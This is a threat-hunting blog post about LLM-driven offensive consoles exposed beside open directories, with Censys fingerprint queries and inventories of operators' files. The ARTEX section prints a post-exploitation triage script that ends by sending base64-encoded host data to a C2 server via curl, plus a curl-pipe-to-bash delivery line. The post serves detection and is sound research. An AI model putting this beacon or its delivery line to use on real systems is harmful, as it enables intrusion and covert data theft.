---
title: "Leaky Operators, Part 1: Hunting AI Red-Team Consoles That Expose Open Directories"
date: 2026-12-16
summary: "Using Athar's console fingerprints on Censys, we found 171 hosts where an AI red-team console and an open directory share an IP, across seven frameworks, and read what those directories reveal about their operators."
author: "Gameel Ali"
tags: [threat-hunting, censys, athar, ai, open-directory, artex]
titleImage: /images/blog/lo-p1-title.jpg
---

*This is Part 1 of a two-part series. Part 2, which repeats the hunt on Hunt.io, is coming soon.*

## Executive summary

Agentic offensive frameworks (AOFs) are LLM-driven consoles that automate reconnaissance, exploitation and reporting. They are no longer only research projects: ARTEX, for example, has been [used in intrusions against South Korean financial organisations](https://hunt.io/blog/artex-south-korea-bank-infrastructure). Their infrastructure is now observable at internet scale, and so are their operators' mistakes.

Using passive [Censys](https://platform.censys.io) data and console fingerprints from the open-source [Athar](https://github.com/Athar-HQ/Athar) rule collection, we looked for hosts that serve an AOF console and an open directory from the same IP address.

A first pass with favicon fingerprints for 13 frameworks found **90 hosts** across five families. A second pass with the same Athar rule selection Part 2 uses on Hunt.io, 42 AOF frameworks, found **171 hosts** across seven families.

On the hosts we examined in depth, the exposed directories revealed [tunnelling tools, out-of-band callback listeners, a file named as validated tokens and what is probably a TLS private key](#antifox-an-operators-entire-working-directory-exposed). They also showed [a post-exploitation beacon aimed at Java applications](#artex-one-script-that-profiles-its-victim), [a Windows privilege-escalation kit](#cyberstrikeai-a-windows-post-exploitation-kit-on-standby), and [what appears to be a full CyberStrikeAI backup and database dump](#cyberstrikeai-the-whole-platform-up-for-download), mirrored on four hosts.

**Key judgments**

- We assess with **high confidence** that ARTEX is the most exposed AOF family in this dataset, accounting for 130 of the 171 hosts (76%) found on 16 December 2026.
- We assess with **moderate confidence** that ARTEX, AntiFox and ScopeWeaver are rebrands of a single codebase. All three share a title template, and ARTEX and AntiFox also share a listening port and front-end stack, while ARTEX shares a favicon with ScopeWeaver. Athar's rule set already groups all three as one family.
- We assess with **moderate confidence** that at least one AntiFox deployment supports live offensive operations rather than testing, based on the volume, naming and recency of files in its exposed home directory.
- We assess with **moderate confidence** that CyberStrikeAI operators are pointing the framework at AI and Java platforms, including MLflow, Langflow, Dify and Nacos, based on scan targets, exploit scripts and payloads across several hosts.
- A console and an open directory on the same host is a **low-volume, high-yield** hunting signal. Few hosts match at any one moment, but each match gives direct visibility into operator activity.

## Background

### Agentic offensive frameworks

AOF consoles are typically self-hosted web applications. The same code is frequently redeployed under new brand names, including ARTEX, ARGOS and NKW, which defeats search queries maintained by hand for each brand.

### Athar: portable fingerprints for hunting

[Athar](https://github.com/Athar-HQ/Athar) is an open-source service-fingerprinting project. Florian Roth ([@Neo23x0](https://github.com/Neo23x0)) authored its specification and CLI, and Gameel Ali ([@MalGamy12](https://github.com/MalGamy12)) leads its rules and research. Athar defines a draft standard for portable YAML rules. Each rule describes one network service by what it exposes on the wire, such as page titles, headers, favicons, TLS certificates and banners. Rules use Sigma-style detection logic and carry their own test cases. From a single rule, the Athar CLI can:

- **convert** it into queries for Censys, Shodan, FOFA, ZoomEye, Modat Magnify, urlscan.io and Hunt.io, each labelled with how faithfully it carries the rule;
- **export** it as a Nuclei template or an Nmap script;
- **scan** live hosts to confirm what a search engine returned;
- **verify** it against its tests, so a rule that stops matching its own example cannot be merged.

AOF infrastructure was Athar's first use case. Without a shared, tested source of truth, every hunt is republished as a separate query string for each engine. Those strings drift apart, break when an engine changes its syntax (Censys retired Legacy Search in September 2026), and cannot be tested.

With one rule per framework as the reference, AI offensive tooling can be tracked as a population, with deployments counted, rebrands followed and families compared, rather than as a scattering of individual hosts.

Athar publishes every converted query in a public [query browser](https://athar-hq.github.io/Athar/#t=censys&c=offensive-tool). A hunter picks a platform (seven search engines, plus Nuclei and Nmap), picks a service and copies a tested query, labelled *exact*, *approximate*, *superset* or *unsupported* according to how faithfully it carries the rule.

At the time of writing, the offensive-tool category alone covers 77 services and 137 rules, and 307 of Athar's 329 rules can be expressed on Censys. Every hunting query in this post can be reproduced from it.

![Athar's query browser, filtered to offensive tools on Censys](/images/blog/lo-p1-figure-01.png)

*Figure 1. Athar's query browser, filtered to offensive tools on Censys: 77 services and 137 rules, each query labelled by how faithfully it carries the rule.*

### Why open directories matter

A console proves only that an AOF is deployed. Red teams and researchers run these frameworks too. What separates an operation from a lab is what surrounds the console.

An open directory on the same host is often the clearest answer. On operator infrastructure, listings routinely expose tooling, target lists, logs and harvested credentials, and internet scanners already index them.

For AOFs the stakes are higher, because the framework itself produces structured artefacts such as task logs, findings and reports. Detecting the co-location turns a fingerprint into intelligence. It separates active operations from idle deployments, indicates what an operator is targeting, and identifies infrastructure to block, report or monitor.

## Methodology

Collection was passive, with two deliberate exceptions, both on 15 December 2026. We opened the directory listing on one ARTEX host and read a single script from it, `fj.sh`, as plain text. We also requested the AntiFox host's listing on port 80, which no longer answered. No other discovered host was contacted, and no file was downloaded or executed.

1. **Fingerprint selection.** For the first pass, console fingerprints for 13 AOFs were taken from Athar's `rules/offensive-tool/` collection. Most key on the console's Shodan-style favicon hash (MurmurHash3). ScopeWeaver, VulnClaw and Decepticon key on the HTML title, with body content added for VulnClaw. The ARTEX rule excludes ScopeWeaver's title because the two share a favicon.
2. **Query conversion.** Each rule was converted to Censys Query Language with `athar convert -t censys`. The converted query covers both host services (`host.services`, discovered by IP) and web properties (`web.endpoints`, discovered by name), but Censys keeps the two as separate records, and the open-directory condition below can only be checked on hosts. A check on 16 December 2026 confirmed that the web-property half returns no results once that condition is added, so the queries in this post use the host half only.
3. **Co-location filter.** One clause was appended to every query. It requires the same host to serve a page titled `Index of /` (Apache or nginx autoindex) or `Directory listing for /` (Python `http.server`).
4. **Enrichment.** For selected hosts, we reviewed the HTTP response bodies that Censys stored at scan time. For a directory listing, the stored body is the listing itself, which allowed review at file level without contacting operator infrastructure.
5. **Second pass.** On 16 December 2026 we repeated the search with the same Athar rule selection Part 2 uses on Hunt.io: 42 AOF frameworks, leaving out the rules Part 2 drops as unsupported, too broad or low-confidence. Each framework's rules were joined with `or` and given the same co-location clause. Some of Athar's Censys conversions use regular expressions, which the free Censys tier does not accept, so a pattern that matches a whole field became an exact match and any other pattern became a substring match. Those matches are case-sensitive, and the substring matches are looser than the originals, so this pass may differ slightly from Athar's exact rules in either direction.

The generic query template:

```
host.services.endpoints.http.favicons.hash_shodan = "<FAVICON_HASH>"
and (host.services.endpoints.http.html_title: "Index of /"
  or host.services.endpoints.http.html_title: "Directory listing for /")
```

Censys also offers an `OPEN_DIRECTORY` label to all Platform users. Customers with the Adversary Investigation module also get parsed listing metadata (`open_directory.files.*`) and a **Suspicious Directory** threat tag ([Censys docs](https://docs.censys.com/docs/platform-open-directory-data-threats)). Both passes match on page titles because they are transparent and available on every account tier. A variant based on the label is planned.

First-pass counts were collected on 14 December 2026 and second-pass counts on 16 December 2026. No IP addresses or hostnames of the hosts we found are published in either part of this series: red teams and researchers run these frameworks too, and some of the hosts expose data that belongs to third parties.

The screenshots are redacted accordingly. Nothing that could identify a victim is published either: no target names or domains, and nothing from credential or token files, which we did not open.

## Findings

In the first pass, five of the 13 frameworks returned at least one co-located host. Eight returned none: RedAmon, AutoCVE, ScopeWeaver, VulnClaw, Strix, Decepticon, DeepAudit and NeuroSploit.

### Second pass: 42 AOF frameworks

The second pass casts a wider net than the favicon fingerprints. It adds title, page-body and certificate rules, follows ARTEX rebrands through the family's title rule, and covers frameworks the first pass did not test. On 16 December 2026 it returned 171 co-located hosts across seven of the 42 frameworks.

![ARTEX accounts for most AOF hosts exposing an open directory (Censys, 16 Dec 2026, Athar rules for 42 frameworks)](/images/blog/lo-p1-figure-02.png)

*Figure 2. Hosts serving an AOF console and an open directory on the same IP, by framework, using Athar's rules for 42 AOF frameworks (Censys, 16 December 2026).*

| Framework | Hosts with console and open directory (16 Dec 2026) |
| --- | --- |
| ARTEX | 130 |
| CyberStrikeAI | 25 |
| PentAGI | 7 |
| Cairn | 4 |
| Pojun | 3 |
| NyxStrike | 1 |
| RedCell | 1 |
| 35 other frameworks | 0 |
| **Total** | **171** |

*Hosts serving an AOF console and an open directory on the same IP, second pass (Censys, 16 December 2026). AntiFox and the other ARTEX rebrands are counted within ARTEX. The total is summed per framework, so a host that matched two families would be counted twice; a combined query to remove duplicates was longer than Censys accepts.*

Against the first pass, part of the increase is time rather than rules: the ARTEX favicon query alone had grown from 66 to 94 hosts by 16 December. The rest comes from the title, body and certificate clauses in Athar's ARTEX family rule. The other 35 frameworks returned no co-located host. Pojun, NyxStrike and RedCell are not examined further here; Pojun is covered in Part 2.

These counts are a snapshot. Censys shows each host as it looks at the moment of the search, and open directories are often short-lived: an operator starts `python3 -m http.server`, copies a few files and stops it a few hours later, and the directory drops out of the next scan.

The second-pass queries are the Censys conversions in [Athar's query browser](https://athar-hq.github.io/Athar/#t=censys&c=offensive-tool), with the co-location clause from the methodology appended. As with the first pass, only their host half can match; the web-property half returns nothing once the clause is added.

## Framework walkthrough

The walkthrough uses the first-pass result cards from 14 December, so its counts (67 ARTEX hosts, for example) differ from the second-pass totals above; every count in this post comes from the free Censys tier on the day stated.

Each family with hits in the first pass is covered in the same order: the top Censys result, our reading of it, and the exact rule that produced it. The result cards show Censys labels, detected software, exposed services and the fields that matched.

By 15 December ARTEX and CyberStrikeAI had each gained hosts, and CyberStrikeAI had reached 16. That churn is itself a finding.

**ARTEX** returned 67 co-located hosts, by far the largest share of the dataset. Figure 3 shows the top result.

![Top ARTEX result in Censys, IP redacted](/images/blog/lo-p1-figure-03.png)

*Figure 3. Top ARTEX result: SSH, a Python directory listing on port 8000 and the ARTEX console on port 8787 (IP redacted).*

ARTEX is the largest and most dispersed cluster in the dataset, with hosts across North America, Europe, the Middle East and East and Southeast Asia. The top result is representative. It runs SSH, a Python `SimpleHTTP` listing on port 8000 and the ARTEX console on port 8787, and Censys labels it `AI` and `OPEN_DIRECTORY`.

The matched fields show three independent signals on one host: the favicon hash and console title on 8787, and the directory listing on 8000.

The geographic spread is consistent with many independent users, although one operator can rent servers in many countries.

**Hunting query (Censys CenQL).** The query below reproduces this result set and can be dropped into your own tooling. [Run it in Censys ↗](https://platform.censys.io/search?q=%28host.services%3A%20%28%28endpoints.http.favicons.hash_shodan%20%3D%20%22-576220750%22%20or%20endpoints.http.favicons.hash_shodan%20%3D%20%22-1898746557%22%29%20and%20not%20endpoints.http.html_title%3A%20%22ScopeWeaver%22%29%29%20and%20%28host.services.endpoints.http.html_title%3A%20%22Index%20of%20/%22%20or%20host.services.endpoints.http.html_title%3A%20%22Directory%20listing%20for%20/%22%29)

```
host.services: (
  (endpoints.http.favicons.hash_shodan = "-576220750"
    or endpoints.http.favicons.hash_shodan = "-1898746557")
  and not endpoints.http.html_title: "ScopeWeaver")
and (
  host.services.endpoints.http.html_title: "Index of /"
  or host.services.endpoints.http.html_title: "Directory listing for /"
)
```

**CyberStrikeAI** is the second-largest family, with 16 co-located hosts by 15 December 2026. Figure 4 shows the top result.

![Top CyberStrikeAI result in Censys, IP redacted](/images/blog/lo-p1-figure-04.png)

*Figure 4. Top CyberStrikeAI result: the console favicon on port 8080 and a Python directory listing on port 8888 (IP redacted).*

CyberStrikeAI's hosts are concentrated in East and Southeast Asia, with a single deployment in North America. The top result is a Linux VPS at a Vietnamese hosting provider. It matches the console favicon on port 8080 and a Python directory listing on port 8888, behind an HAProxy front end and a login page. Server location does not show where the users are, so this says more about hosting choices than about who runs the platform.

**Hunting query (Censys CenQL).** The query below reproduces this result set and can be dropped into your own tooling. [Run it in Censys ↗](https://platform.censys.io/search?q=%28host.services%3A%20%28endpoints.http.favicons.hash_shodan%20%3D%20%22-1349384020%22%20or%20endpoints.http.favicons.hash_shodan%20%3D%20%22-1938875522%22%29%29%20and%20%28host.services.endpoints.http.html_title%3A%20%22Index%20of%20/%22%20or%20host.services.endpoints.http.html_title%3A%20%22Directory%20listing%20for%20/%22%29)

```
host.services: (
  endpoints.http.favicons.hash_shodan = "-1349384020"
  or endpoints.http.favicons.hash_shodan = "-1938875522")
and (
  host.services.endpoints.http.html_title: "Index of /"
  or host.services.endpoints.http.html_title: "Directory listing for /"
)
```

### All CyberStrikeAI results, host by host

By 15 December 2026 the CyberStrikeAI result set had grown to 16 hosts. We reviewed the stored Censys record for every one of them. The table summarises what each exposes, with addresses withheld and hosts that serve identical content grouped together.

| Hosts | Location and network | Console port | Listing port(s) | What the open directory holds | Our read |
| --- | --- | --- | --- | --- | --- |
| 4 | Hong Kong, CTG Server (adjacent addresses) | 443 | 8899 | `csai-<timestamp>.tgz` (148 MB) and `csai-db-<timestamp>.db.gz` (129 MB) | Apparently a full platform backup and database dump, mirrored by one operator |
| 1 | Hong Kong, UCloud | 8080 | 80, 8000, 8001, 8088, 8448, 18080 | 315 files: beacons and implants, FOFA queries for MLflow servers, Nacos scanners and a note describing an unpublished Nacos vulnerability, JDWP exploitation scripts, a Groovy RCE proof of concept, a CVE-2024-36104 script, Dify and Langflow reconnaissance, CTF flag files | The busiest workspace in the family, aimed largely at AI and Java infrastructure |
| 1 | Singapore, Alibaba Cloud | 8080 | 80, 8000, 8123, 8899 | 101 files: subdomain and directory brute-forcing, JWT forging, SQL injection probing, a Spring Boot Actuator environment dump, a Struts2 test suite, captcha samples and two finished penetration-test reports | An active web-application intrusion workspace |
| 2 | Hong Kong, NetSec (adjacent addresses) | 8080 | 80 and 9090 | 25 files: one web shell saved under many names that evade upload filters (`zz.php.`, `zz.php%20`, `zz.php5`, `zz.phtml`, `zz.asp`, `zz.aspx`), a `web.config` and an image probe | An upload-bypass fuzzing kit, mirrored on two hosts |
| 1 | Beijing, China Telecom IDC | 8090 | 8081 | `JuicyPotato.exe` and `zz_9f3a.aspx` | Windows privilege escalation and web-shell staging |
| 1 | Los Angeles, TGL | 8080 and 8081 | 8011 | `Exploit.class` | A Java class served for remote class loading, the delivery step in JNDI injection attacks such as Log4Shell |
| 1 | Hong Kong, Lucid | 443 | 8090 | `py_listener.py`, `s.sh`, `start_1412.sh` and session logs, one marked `pre_reboot` | A reverse-shell listener that has caught sessions |
| 1 | Hong Kong, Cognet Cloud | 8080 | 65211 | One randomly named folder | Shares the host with an "IM phishing drill platform" on port 8443, which fits red-team exercise infrastructure |
| 1 | Shanghai, Tencent Cloud | 8090 | 80 | 26 files: job-site scrapers, personal job-application documents and a CUDA build named `pfminer-cuda12` | A personal developer server running many AI side projects; probably not an operator |
| 1 | Ho Chi Minh City, Tino Group | 8080 | 8888 | Empty | Low signal |
| 1 | Tokyo, AS963 | 8080 | 80 | Empty | Low signal |
| 1 | Sepang, CloudValley | 7897 | 8081 | `test.csv` | Low signal |

Four patterns stand out across the family:

- **Concentration.** Eleven of the 16 hosts sit in Hong Kong or mainland China.
- **Mirrored clusters.** Two groups of adjacent addresses serve byte-identical listings. Some operators deploy CyberStrikeAI in small fleets rather than one box at a time.
- **A spectrum of intent.** The matches range from empty listings and a personal developer server to full intrusion workspaces. A fingerprint match is a lead, not a verdict, and each host needs triage.
- **AI and Java infrastructure as targets.** MLflow, Langflow, Dify and Nacos on one host, and JDWP, Groovy, Struts2 and remote class loading across several, echo the Java focus of the ARTEX `fj.sh` script. AI-driven tooling is being pointed at AI and Java platforms.

We did not open any of these files. The personal documents on the Shanghai host and the named reports on the Singapore host are deliberately not identified here.

**PentAGI** returned six co-located hosts. Figure 5 shows the top result.

![Top PentAGI result in Censys, IP redacted](/images/blog/lo-p1-figure-05.png)

*Figure 5. Top PentAGI result: the console on port 443 and a directory listing on high port 28106 (IP redacted).*

PentAGI's six hosts sit in south-eastern Europe, mainland China and the Singapore and Indonesia region. The top result serves the console on port 443 behind nginx and its directory listing on high port 28106, a choice that evades scans limited to common web ports. At this volume, each host is best treated as an individual lead rather than evidence of a trend.

**Hunting query (Censys CenQL).** The query below reproduces this result set and can be dropped into your own tooling. [Run it in Censys ↗](https://platform.censys.io/search?q=%28host.services%3A%20%28endpoints.http.favicons.hash_shodan%20%3D%20%221567951828%22%20or%20endpoints.http.favicons.hash_shodan%20%3D%20%22535491455%22%20or%20endpoints.http.favicons.hash_shodan%20%3D%20%22-1596753120%22%29%29%20and%20%28host.services.endpoints.http.html_title%3A%20%22Index%20of%20/%22%20or%20host.services.endpoints.http.html_title%3A%20%22Directory%20listing%20for%20/%22%29)

```
host.services: (
  endpoints.http.favicons.hash_shodan = "1567951828"
  or endpoints.http.favicons.hash_shodan = "535491455"
  or endpoints.http.favicons.hash_shodan = "-1596753120")
and (
  host.services.endpoints.http.html_title: "Index of /"
  or host.services.endpoints.http.html_title: "Directory listing for /"
)
```

**Cairn** returned three co-located hosts. Figure 6 shows the top result.

![Top Cairn result in Censys, IP redacted](/images/blog/lo-p1-figure-06.png)

*Figure 6. Top Cairn result: the console on port 8000, Index of / listings on ports 80 and 443, and VPN services (IP redacted).*

Cairn's three hosts are split between Central Europe and Singapore. The top result sits on a large cloud provider's network and runs a dense mix of services. The console is on port 8000 and `Index of /` listings are on 80 and 443, alongside L2TP, IKE and NTP. Censys labels it `AI`, `REMOTE_ACCESS`, `VPN` and `WEAK_KEY_EXCHANGE`.

That profile fits a general-purpose cloud host as well as dedicated attack infrastructure, so ownership of the listing should be confirmed before drawing conclusions.

**Hunting query (Censys CenQL).** The query below reproduces this result set and can be dropped into your own tooling. [Run it in Censys ↗](https://platform.censys.io/search?q=%28host.services.endpoints.http.favicons.hash_shodan%20%3D%20%22762324858%22%29%20and%20%28host.services.endpoints.http.html_title%3A%20%22Index%20of%20/%22%20or%20host.services.endpoints.http.html_title%3A%20%22Directory%20listing%20for%20/%22%29)

```
host.services.endpoints.http.favicons.hash_shodan = "762324858"
and (
  host.services.endpoints.http.html_title: "Index of /"
  or host.services.endpoints.http.html_title: "Directory listing for /"
)
```

**AntiFox** returned a single co-located host, shown in Figure 7.

![AntiFox result in Censys, IP redacted](/images/blog/lo-p1-figure-07.png)

*Figure 7. The single AntiFox result: the console on port 8787 and Python listings on ports 80 and 443 (IP redacted).*

AntiFox returned a single host, on a low-cost US VPS provider. The console on port 8787 and Python listings on ports 80 and 443 share the machine with nine further services. One match cannot characterise AntiFox operators as a group, but it is the highest-yield lead in the dataset and is examined in detail below.

**Hunting query (Censys CenQL).** The query below reproduces this result set and can be dropped into your own tooling. [Run it in Censys ↗](https://platform.censys.io/search?q=%28host.services.endpoints.http.favicons.hash_shodan%20%3D%20%22-1356779733%22%29%20and%20%28host.services.endpoints.http.html_title%3A%20%22Index%20of%20/%22%20or%20host.services.endpoints.http.html_title%3A%20%22Directory%20listing%20for%20/%22%29)

```
host.services.endpoints.http.favicons.hash_shodan = "-1356779733"
and (
  host.services.endpoints.http.html_title: "Index of /"
  or host.services.endpoints.http.html_title: "Directory listing for /"
)
```

## Deep dive: inside the open directories

Censys stores the HTTP response body it captures during each scan, so for a directory listing the stored body *is* the listing. We used those stored responses to examine the hosts below without touching operator infrastructure.

A direct visit discloses the analyst's IP address to the operator and risks loading hostile content, so we made only two, deliberate exceptions on 15 December 2026: we opened the ARTEX listing and read its `fj.sh` script as plain text, and we requested the AntiFox listing on port 80, which no longer answered.

Nothing was saved or executed. Elsewhere, the analysis rests on file and folder names, which show what operators are doing but not what the files contain.

In the screenshots that follow, the yellow highlights with amber outlines are ours. They mark the lines discussed in the text.

### AntiFox: an operator's entire working directory, exposed

AntiFox returned only one host, but it turned out to be the most revealing machine in the dataset. Before a single file is examined, its service profile already sets the scene: a mail sink, several Python file servers and the AntiFox console, all on one low-cost virtual private server.

![Censys host summary for the AntiFox host, IP redacted](/images/blog/lo-p1-figure-08.png)

*Figure 8. AntiFox host summary on 14 December 2026: 12 exposed services on a US virtual private server (IP and domains redacted).*

The host's forward DNS includes a cryptocurrency-themed domain. On 14 December the AntiFox console listened on port 8787. A Python `SimpleHTTP/0.6` server on Python 3.13.5 published the same directory on ports 80 and 443 (both listings had the same body hash), and port 8080 carried a further open-directory label.

The SMTP service on port 25 identified itself as `sink`, which points to a mail sink built to capture inbound email rather than a real mail server.

![The AntiFox open directory with tunnelling tools and crack, dump and exfil folders highlighted](/images/blog/lo-p1-figure-09.png)

*Figure 9. The AntiFox open directory as stored by Censys: the operator's home directory, with tunnelling tools and crack/, dump/ and exfil/ folders.*

The listing holds more than 150 entries, and it is the operator's home directory: `.bashrc`, `.profile` and `.ssh/` sit at its root. The file names fall into clear groups:

| Activity | Example file and folder names |
| --- | --- |
| Tunnelling and pivoting | `chisel`, `chisel_win.exe`, `i1271_fwd.py`, `i1332_tun.py`, `i2919b_socat.log`, `relay2525.py` |
| Out-of-band and callback capture | `ssrf_listener_2177.py`, `ssrf_hits.log`, `oob_listener.out`, `httpsink8099.py`, `smtpsink.py`, `wh_listener.py` |
| Reconnaissance and enumeration | `rscan.py`, `sweep101.py`, `mysqlhunt.py`, `envscan/`, `i219773_enum_hosts.py`, `i219773_enum_users.py`, `i219773_vhost_probe.py` |
| Credential and data handling | `crack/`, `dump/`, `exfil/`, `i1778_tokens_ok.txt`, `i1778_claim_orgs.json`, `nfs105_listing.tsv` |
| Campaigns | `i219773_campaign.py`, `i219773_ssh_camp.py`, `pairscamp.py` |
| Key material | `i2605.crt`, `i2605.key`, `.ssh/` |

Three details stand out. First, most files carry an `i<number>_` prefix, which looks like per-task numbering, consistent with an agent framework that opens a numbered job for each target or objective.

Second, a file named `i1778_tokens_ok.txt` beside `i1778_claim_orgs.json` suggests a batch of credentials or tokens that were checked and confirmed as working.

Third, a folder dated `export_ag_20261202` shows the host was in active use in early December 2026. The `i2605.key` file beside `i2605.crt` is probably the private key for that certificate. If so, any visitor could impersonate the operator's own listeners.

![The AntiFox console service on port 8787, IP redacted](/images/blog/lo-p1-figure-10.png)

*Figure 10. The AntiFox console on port 8787, titled "AntiFox — 自主渗透测试控制台" (IP redacted).*

When we requested the AntiFox listing on port 80 directly on 15 December 2026 to review its scripts, it no longer answered. Within a day of the Censys scan the port 80 listing had gone, and by 16 December only four of the host's services were left, which is typical of this infrastructure and is why the stored responses matter.

### ARTEX: one script that profiles its victim

Not every exposed directory is a sprawling workspace. The top ARTEX host shares exactly one file, and that restraint is telling in itself: this server appears to exist to hand a single payload to compromised machines.

![The ARTEX open directory with fj.sh highlighted](/images/blog/lo-p1-figure-11.png)

*Figure 11. The top ARTEX host's open directory on port 8000, holding a single file, fj.sh.*

The directory is served by Python's `http.server` and was still live on 15 December 2026, which allowed the script itself to be reviewed.

![fj.sh with the Java discovery, PID 1 inspection and exfiltration lines highlighted](/images/blog/lo-p1-figure-12.png)

*Figure 12. fj.sh as served from the ARTEX host, with line numbers (C2 address redacted).*

It is a triage script, the first thing an operator runs after landing code execution. It is built from five routines, and each one shows what the operator intends to do next.

```bash
O=/tmp/fj_out.txt
{
    # collection routines 2 to 4
} > "$O" 2>&1
```

All collection runs inside a single command group whose standard output and standard error are redirected to one file in `/tmp`. Nothing reaches the terminal, and the only write location is a directory every account can use, so the script behaves the same whatever user the exploit landed as.

```bash
echo "=== HOST ==="; hostname
echo "=== ID ==="; id
echo "=== PWD ==="; pwd
echo "=== OS ==="; head -3 /etc/os-release 2>/dev/null
```

Each probe writes a labelled section, so the report is easy to parse by machine, which suits an agent that reads the output and decides its next step. The `id` output shows whether execution landed as root or as a service account. Suppressing errors on `/etc/os-release` shows that the author expects minimal or containerised systems where the file may not exist.

```bash
echo "=== JAVA ==="; ps -ef 2>/dev/null | grep -i java | grep -v grep | head -3
```

Java is the only process the script searches for by name, and it keeps just the first three matches. This routine gives the operator's intent away. The entry point was probably a Java web application, and the full command line captured here typically exposes `-D` system properties, `-jar` paths and configuration locations, sometimes with credentials embedded.

```bash
echo "=== PORTS ==="; (ss -lntp 2>/dev/null || netstat -lntp 2>/dev/null) | head -15
echo "=== APP ==="; ls -l /proc/1/cwd 2>/dev/null; tr '\0' ' ' < /proc/1/cmdline 2>/dev/null; echo
```

The port listing, with `ss` falling back to `netstat` on older systems, maps the services bound to the host: databases, caches and admin interfaces that become lateral-movement targets.

The `/proc/1` probe is the subtlest part of the script. Process 1 is the init system on an ordinary server, but inside a container it is the application itself. Reading its working directory and command line therefore answers two questions at once: is this a container, and what exactly is the workload?

```bash
B=$(base64 -w0 "$O" 2>/dev/null || base64 "$O" | tr -d '\n')
curl -s --max-time 8 "http://<C2>:8000/out/$B" >/dev/null 2>&1
```

The report is base64-encoded into a single line, with a fallback for minimal `base64` builds that lack `-w0`, and appended to the URL path of one silent GET request to the staging server.

No receiving endpoint is needed. Python's `http.server` logs every request line, 404s included, so the operator decodes the report straight from the server log while the victim sees nothing. The channel costs nothing, blends into ordinary web traffic and reuses a port that is already open.

It is a post-exploitation triage beacon, not malware in the persistent sense. It is delivered by a one-liner such as `curl http://<C2>:8000/fj.sh | bash` immediately after remote code execution against a Java web application, and its output feeds the agent's next decision. The heavy use of fallbacks (`ss` or `netstat`, two `base64` forms, errors suppressed everywhere) reads like code written to run unattended across many unknown targets.

**Indicators from fj.sh**

| Type | Indicator | Context |
| --- | --- | --- |
| File path | `/tmp/fj_out.txt` | Collection file written on the victim |
| URL pattern | `http://<C2>:8000/fj.sh` | Stage download |
| URL pattern | `http://<C2>:8000/out/<base64>` | Exfiltration of the triage report |
| Process chain | `java` → `sh` or `bash` → `curl` | Execution after remote code execution |

On another ARTEX host, the file names traced an attempt to take over the admin panel of a content management system, from mapping its API to what appear to be captured admin sessions. Some writes seem to have been rehearsed with harmless requests first, and the original state was saved so it could be restored. We leave out the details because the target appeared to be a live system.

### CyberStrikeAI: a Windows post-exploitation kit on standby

Two files are enough to reconstruct an attack chain. This CyberStrikeAI host keeps its Windows tooling one port away from the console that drives it, ready to be pulled onto a compromised web server.

![CyberStrikeAI listing with JuicyPotato.exe and the ASPX web shell highlighted](/images/blog/lo-p1-figure-13.png)

*Figure 13. A CyberStrikeAI host staging JuicyPotato.exe and an ASPX web shell on port 8081, beside the console on port 8090 (IP redacted).*

The host, on a Beijing data-centre network, serves a two-file listing on port 8081, next to its console on 8090: `JuicyPotato.exe` and `zz_9f3a.aspx`. JuicyPotato is a well-known Windows privilege-escalation tool that abuses service-account token impersonation to reach SYSTEM.

The randomly named `.aspx` file is consistent with a web shell staged for IIS. Together they describe a classic chain: plant an ASPX web shell on an IIS server, land as the low-privilege application-pool identity, then run JuicyPotato to escalate to SYSTEM. The Linux host is only the staging point; the targets are probably Windows web servers.

### CyberStrikeAI: the whole platform up for download

The most consequential exposure in the dataset is also the simplest listing: two archives, four hosts and no access control of any kind.

![CyberStrikeAI backup listing with the platform archive and database dump highlighted](/images/blog/lo-p1-figure-14.png)

*Figure 14. The identical listing served by four CyberStrikeAI hosts: a 148 MB platform backup and a 129 MB database dump (IP and file timestamps redacted).*

Four CyberStrikeAI hosts in the same /24 on one provider serve an identical `Index of /` listing on port 8899. It holds two files dated 5 December 2026: `csai-<timestamp>.tgz` (148 MB) and `csai-db-<timestamp>.db.gz` (129 MB).

The names point to a full CyberStrikeAI installation backup and a dump of its database, both taken on 4 December. The console assets on these hosts carry version strings dated as late as 15 November 2026, for features such as a vulnerability workspace and a domain browser.

An AOF database typically holds projects, targets, task history and findings. If that is what this archive contains, it is the operator's entire operational record, published on four addresses. We did not download it. This is the most significant exposure in the dataset.

### A shared lineage

ARTEX, AntiFox and ScopeWeaver appear to share one codebase, and Athar's ARTEX family rule already encodes this. Most rebrands of the console keep the phrase "Autonomous Penetration Testing Console", in one of several languages, in the page title, so a title search finds most of them. OPX is an exception: it changes that part of the title and has its own rule.

The AntiFox and ARTEX consoles examined above fit the pattern. Both consoles run on Next.js, listen on port 8787 and use the title `<NAME> — 自主渗透测试控制台`. ScopeWeaver's rule targets the same title, and ARTEX shares a favicon with ScopeWeaver.

Treating these deployments as one family rather than separate tools means a title condition in each language can track most of them. For the Chinese title:

```
host.services.endpoints.http.html_title: "自主渗透测试控制台"
```

Athar's query browser makes the family explicit. Its ARTEX entry lists AntiFox, OPX and ScopeWeaver as members of the ARTEX family, alongside an ARTEX access gateway and an ARTEX-associated TLS certificate. The family query matches the console title in Chinese, Korean, English, Portuguese, Russian, Japanese and Vietnamese.

![The ARTEX family entry in Athar's query browser](/images/blog/lo-p1-figure-15.png)

*Figure 15. The ARTEX family entry in Athar's query browser: 16 Censys queries, covering AntiFox, OPX, ScopeWeaver and the console title in seven languages.*

## Conclusion

AI is compressing the time it takes to run an offensive operation, but it has not improved operator discipline. Many operators, most of them running ARTEX, serve their working files from the same host as their console.

For hunters, that is a passive signal that few hosts match at any one moment, and it turns an infrastructure fingerprint into visibility of what these frameworks are actually used for. Portable, tested rules such as Athar's make that visibility repeatable across search engines and durable across rebrands.

*Coming soon: Leaky Operators, Part 2: Re-running the Hunt on Hunt.io. It runs 42 AOF frameworks from Athar through Hunt.io, covers Pojun, and uses Hunt.io's AttackCapture copies to look inside the directories, including the full source of an ARTEX fork.*

## Appendix: first-pass console fingerprints

The open-directory clause from the methodology section is added to every fingerprint below.

| Framework | Match type | Fingerprint |
| --- | --- | --- |
| ARTEX | Favicon hash | `-576220750`, `-1898746557` (excluding title "ScopeWeaver") |
| CyberStrikeAI | Favicon hash | `-1349384020`, `-1938875522` |
| PentAGI | Favicon hash | `1567951828`, `535491455`, `-1596753120` |
| Cairn | Favicon hash | `762324858` |
| AntiFox | Favicon hash | `-1356779733` |
| RedAmon | Favicon hash | `964522141`, `-1953467025` |
| AutoCVE | Favicon hash | `1166126950` |
| Strix | Favicon hash | `-566184040` |
| DeepAudit | Favicon hash | `-757437337` |
| NeuroSploit | Favicon hash | `-1162147578` |
| ScopeWeaver | HTML title | "ScopeWeaver" and "Autonomous Penetration Testing Console" (or its Chinese, Korean, Portuguese or Russian localisation) |
